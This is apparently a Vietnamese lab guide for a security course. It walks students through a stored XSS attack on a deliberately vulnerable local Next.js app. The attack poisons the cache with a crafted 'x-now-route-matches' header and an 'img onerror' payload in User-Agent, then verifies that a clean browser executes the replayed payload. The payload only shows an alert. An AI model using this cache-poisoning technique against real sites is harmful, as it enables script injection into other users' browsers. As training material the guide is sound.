# CP2 — Câu 2: Stored XSS qua Cache Poisoning

## Mục tiêu

Chứng minh route `/xss` có thể phát lại HTML do attacker kiểm soát cho một
browser nạn nhân và browser thực thi payload đó trong origin của victim.

CP2 là bài độc lập với CP1: chỉ dùng `/xss` và header `User-Agent`. Demo thủ
công quan sát popup `alert`; runner tự động dùng DOM flag `data-lab07-xss`.
Không dùng marker hay evidence của `/dos`.

Payload thủ công của lab chỉ bật một hộp thoại `alert` cục bộ để nhìn thấy XSS
đã chạy; không đọc cookie/dữ liệu nhạy cảm và không gửi network request ra ngoài:

```html
<img src=x onerror="alert('LAB07 XSS')">
```

> Runner tự động (`run-xss` / `run-xss-browser`) dùng payload tương đương nhưng
> đặt DOM flag vô hình `document.documentElement.dataset.lab07Xss='executed'`
> thay cho `alert`, vì headless browser tự dismiss `alert` và không kiểm tra
> bằng máy được. Popup thủ công và DOM flag tự động là bằng chứng của cùng một
> hành vi thực thi.

## Chuẩn bị

Khởi động bản dễ tổn thương và tạo trạng thái cache mới cho **riêng câu 2**:

```bash
cd lab/lab07-nextjs-cache-chain
./script.sh up 14.2.6
./script.sh reset
```

## Bước 1 — Baseline và nguồn attacker-controlled

Gửi một `User-Agent` vô hại tới `/xss`:

```bash
curl -i --fail \
  -H 'User-Agent: CP2-XSS-BASELINE' \
  http://127.0.0.1:3007/xss
```

Xác nhận response là HTML, không shared-cache và phần tử
`id="announcement"` chứa `CP2-XSS-BASELINE`. Đây là bằng chứng rằng
`User-Agent` đi vào nội dung route.

Route này cố ý dùng unsafe HTML sink cho mục đích đào tạo. Giá trị baseline chỉ
là text nên chưa chứng minh XSS; mục tiêu tiếp theo là cache replay khiến giá
trị attacker-controlled đến với browser sạch.

## Bước 2 — Poison bằng payload cục bộ

Gửi crafted HTML request. Giữ nguyên shell quoting của payload:

```bash
curl -i --fail \
  -H 'x-now-route-matches: 1' \
  -H "User-Agent: <img src=x onerror=\"alert('LAB07 XSS')\">" \
  'http://127.0.0.1:3007/xss'
```

Response poison phải có:

| Trường | Kỳ vọng |
| --- | --- |
| `Content-Type` | `text/html` |
| `Cache-Control` | chứa `s-maxage=1, stale-while-revalidate` |
| `id="announcement"` | chứa payload `<img …>` của lab |
| `id="render-id"` | UUID để đối chiếu clean request |

Lưu raw response và gọi UUID đó là `XSS_POISON_RENDER_ID`.

## Bước 3 — Browser nạn nhân nhận replay và thực thi payload

Ngay sau bước 2 (cache còn trong cửa sổ `s-maxage=1` + stale-while-revalidate),
mở **một browser local** tại URL sạch sau, không thêm header hoặc query attack:

```text
http://127.0.0.1:3007/xss
```

PASS khi một **popup `alert` hiện dòng `LAB07 XSS`** bật lên ngay khi trang tải —
đây là bằng chứng browser đã parse và thực thi payload được phát lại từ cache.
Nếu không thấy popup (cache đã hết hạn), lặp lại bước 2 rồi mở lại ngay.

Trong Network panel của cùng request `/xss`, lưu response/header để chứng minh:

- request URL sạch, không có `__nextDataReq` hoặc `x-now-route-matches`;
- response có `Content-Type: text/html`;
- body replay `announcementHtml` và `renderId` bằng poison response.

Payload chỉ hiện dưới dạng text (không có popup), hoặc chỉ nằm trong JSON với
MIME JSON, không được tính là XSS thành công. Popup `alert` mới là bằng chứng
browser đã thực thi payload.

## Kiểm tra tự động

Runner HTTP kiểm tra clean response replay payload HTML và lưu raw response:

```bash
./script.sh reset
./script.sh run-xss
```

Kết quả cần có:

```json
{
  "nativeReplay": true,
  "replayServedAsHtml": true
}
```

`replayServedAsHtml: true` xác nhận clean response replay payload với
`Content-Type` HTML ở tầng HTTP. Nó không thay thế evidence DevTools rằng DOM
flag trong browser thực sự là `executed`.

Runner browser chạy bằng Playwright Docker pin và kiểm tra DOM flag thật:

```bash
./script.sh reset
./script.sh run-xss-browser
```

PASS khi `summary.json` trong `evidence/xss-browser-14.2.6/` có:

```json
{
  "branch": "A",
  "browserExecuted": true,
  "domFlag": "executed"
}
```

## Bài nộp và kết luận

Nộp baseline response, poison response, Network evidence của clean browser
request và kết quả Console. Giải thích riêng hai điều kiện:

1. cache poisoning phát lại response attacker-controlled cho request sạch;
2. unsafe HTML sink biến nội dung được phát lại thành markup thực thi được.

Thiếu một trong hai điều kiện thì không kết luận Stored XSS thành công.
